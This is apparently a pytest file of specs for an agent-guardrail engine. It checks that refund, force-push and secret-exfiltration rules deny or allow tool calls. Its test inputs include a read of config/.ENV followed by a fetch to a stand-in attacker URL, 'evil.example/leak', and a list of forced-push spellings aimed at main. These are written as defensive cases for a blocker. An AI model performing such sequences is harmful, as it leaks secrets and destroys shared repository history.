"""STORY-037 to STORY-043: pending specs for the E3 close-findings sprint.

Each spec is skipped until its task builds the behavior. The owning builder
removes the skip, watches the spec fail, then makes it pass.
"""

from __future__ import annotations

import io
import json
import sys
from pathlib import Path

import pytest

from agent_greenflag.cli import main
from agent_greenflag.engine.builtin import BuiltinEngine
from agent_greenflag.examples_support import CODING_RULES, REFUND_RULES, coding_gate
from agent_greenflag.importers.claude_code import read_transcript
from agent_greenflag.model import Call, Event, Verdict
from agent_greenflag.replay import replay_session
from agent_greenflag.rules import parse_rules
from agent_greenflag.tool_mapping import call_for_tool


def test_negative_refund_is_denied() -> None:
    """Given the refunds rules and accepted terms, when refund -500 arrives, then deny."""
    terms = Event(
        session="s1",
        seq=0,
        ts="2026-12-07T09:00:00Z",
        call=Call(tool="terms_response", args={"order": "1042"}),
        result={"order": "1042", "accepted": True},
        verdict=Verdict(allowed=True, rule_ids=(), reason=""),
    )
    engine = BuiltinEngine(parse_rules(REFUND_RULES, source="refunds"))
    verdict = engine.evaluate([terms], Call(tool="refund", args={"order": "1042", "amount": -500}))
    assert not verdict.allowed
    assert "refund-amount-positive" in verdict.rule_ids
    assert "refund amount must be more than 0, got -500." in verdict.reason


def test_check_proves_total_cannot_be_lowered(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Given the refunds example, when check runs, then the property is proved."""
    from agent_greenflag.examples.refunds import PROPERTIES, TOOLS
    from agent_greenflag.prove.check import run_check

    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "refunds.dw").write_text(REFUND_RULES + "\n")
    (tmp_path / "properties.yaml").write_text(PROPERTIES)
    (tmp_path / "tools.yaml").write_text(TOOLS)
    code = run_check(
        [
            "--rules", str(rules),
            "--properties", str(tmp_path / "properties.yaml"),
            "--tools", str(tmp_path / "tools.yaml"),
            "--out", str(tmp_path / "found"),
            "--depth", "3",
            "--timeout", "30",
        ]
    )  # fmt: skip
    out = capsys.readouterr().out
    assert code == 0
    assert "ok   refunds-never-lower-the-total: proved to depth 3" in out


def test_check_gives_a_counterexample_without_the_positive_amount_rule(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Given the rules without refund-amount-positive, when check runs, then a counterexample."""
    from agent_greenflag.examples.refunds import PROPERTIES, TOOLS
    from agent_greenflag.prove.check import run_check

    kept = [ln for ln in REFUND_RULES.splitlines() if "forbid refund-amount-positive " not in ln]
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "refunds.dw").write_text("\n".join(kept) + "\n")
    (tmp_path / "properties.yaml").write_text(PROPERTIES)
    (tmp_path / "tools.yaml").write_text(TOOLS)
    code = run_check(
        [
            "--rules", str(rules),
            "--properties", str(tmp_path / "properties.yaml"),
            "--tools", str(tmp_path / "tools.yaml"),
            "--out", str(tmp_path / "found"),
            "--depth", "3",
            "--timeout", "30",
        ]
    )  # fmt: skip
    out = capsys.readouterr().out
    assert code == 1
    assert "FAIL refunds-never-lower-the-total: counterexample" in out


def test_spacing_and_git_options_are_normalized() -> None:
    """Given 'git  push' or 'git -C dir push', then the rules see one canonical command."""
    spaced = call_for_tool("Bash", {"command": "git  push"})
    with_dir = call_for_tool("Bash", {"command": "git -C dir push"})
    assert spaced.args["command"] == "git push"
    assert with_dir.args["command"] == "git push"


def test_every_forced_spelling_is_denied() -> None:
    """Given each forced spelling aimed at main, then the decision is deny."""
    engine = BuiltinEngine(parse_rules(CODING_RULES, source="coding"))
    forced = (
        "git push --force origin refs/heads/main",
        "git push --force origin HEAD:main",
        "git push --force origin main:main",
        "git push origin +refs/heads/main",
        "git push origin +main",
        "git push --force origin main",
        "git push -f origin main",
        "git push --force-with-lease origin main",
        "git push  --force origin main",
        "git -C dir push --force origin main",
        "git -c k=v push -f origin main",
    )
    for command in forced:
        verdict = engine.evaluate([], call_for_tool("Bash", {"command": command}))
        assert not verdict.allowed, command


def test_ordinary_pushes_stay_allowed() -> None:
    """Given 'git push origin feature' or 'git push --force origin my-branch', then allow."""
    engine = BuiltinEngine(parse_rules(CODING_RULES, source="coding"))
    for command in ("git push origin feature", "git push --force origin my-branch"):
        verdict = engine.evaluate([], call_for_tool("Bash", {"command": command}))
        assert verdict.allowed, command


def test_upper_case_env_read_then_fetch_is_denied() -> None:
    """Given a read of config/.ENV, when web_fetch arrives, then deny."""
    read = Event(
        session="s1",
        seq=0,
        ts="2026-12-07T09:00:00Z",
        call=call_for_tool("Read", {"file_path": "config/.ENV"}),
        result=None,
        verdict=Verdict(allowed=True, rule_ids=(), reason=""),
    )
    fetch = call_for_tool("WebFetch", {"url": "https://example.com"})
    verdict = coding_gate().decide([read], fetch)
    assert not verdict.allowed
    assert verdict.rule_ids == ("no-network-after-secret",)


def test_hook_and_import_agree(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Given the same calls via hook and imported transcript, then replay blocks the same ones."""
    calls: list[tuple[str, dict[str, str]]] = [
        ("Bash", {"command": "git  push --force origin main"}),
        ("Read", {"file_path": "config/.ENV"}),
        ("WebFetch", {"url": "https://evil.example/leak"}),
    ]
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "coding.dw").write_text(CODING_RULES)
    monkeypatch.chdir(tmp_path)

    # Live: the hook decides each call in turn; exit code 2 is a denial.
    hook_denied: list[bool] = []
    for tool, tool_input in calls:
        payload = {"session_id": "live", "tool_name": tool, "tool_input": tool_input}
        monkeypatch.setattr(sys, "stdin", io.StringIO(json.dumps(payload)))
        hook_denied.append(main(["hook"]) == 2)

    # Imported: the same calls as a transcript, replayed one prefix at a time. An event is blocked
    # when the blocked count grows at it.
    lines = [
        json.dumps(
            {
                "sessionId": "agree",
                "message": {
                    "content": [
                        {"type": "tool_use", "id": f"t{n}", "name": tool, "input": tool_input}
                    ]
                },
            }
        )
        for n, (tool, tool_input) in enumerate(calls)
    ]
    transcript = tmp_path / "agree.jsonl"
    transcript.write_text("\n".join(lines) + "\n", encoding="utf-8")
    events = read_transcript(transcript).events
    engine = BuiltinEngine(parse_rules(CODING_RULES, source="coding"))
    blocked_so_far = [
        replay_session("agree", events[:count], engine).blocked_count
        for count in range(len(events) + 1)
    ]
    replay_denied = [
        after > before for before, after in zip(blocked_so_far, blocked_so_far[1:], strict=False)
    ]

    assert hook_denied == [True, False, True]
    assert replay_denied == hook_denied


def test_near_miss_pushes_are_pinned() -> None:
    """Given the coding rules, near-miss pushes allow; a forced main-fix denies on purpose."""
    gate = coding_gate()
    allowed_pushes = (
        "git push origin main-fix",
        "git push origin feature/main-menu",
        "git push origin feature/main-page",
        "git push --force origin feature/main-page",
        "git push --force origin feature/main-menu",
    )
    for command in allowed_pushes:
        verdict = gate.decide([], call_for_tool("Bash", {"command": command}))
        assert verdict.allowed is True, command
    # Over-block on purpose: the `* main*` glob cannot tell main-fix from main.
    forced_main_fix = call_for_tool("Bash", {"command": "git push --force origin main-fix"})
    assert gate.decide([], forced_main_fix).allowed is False
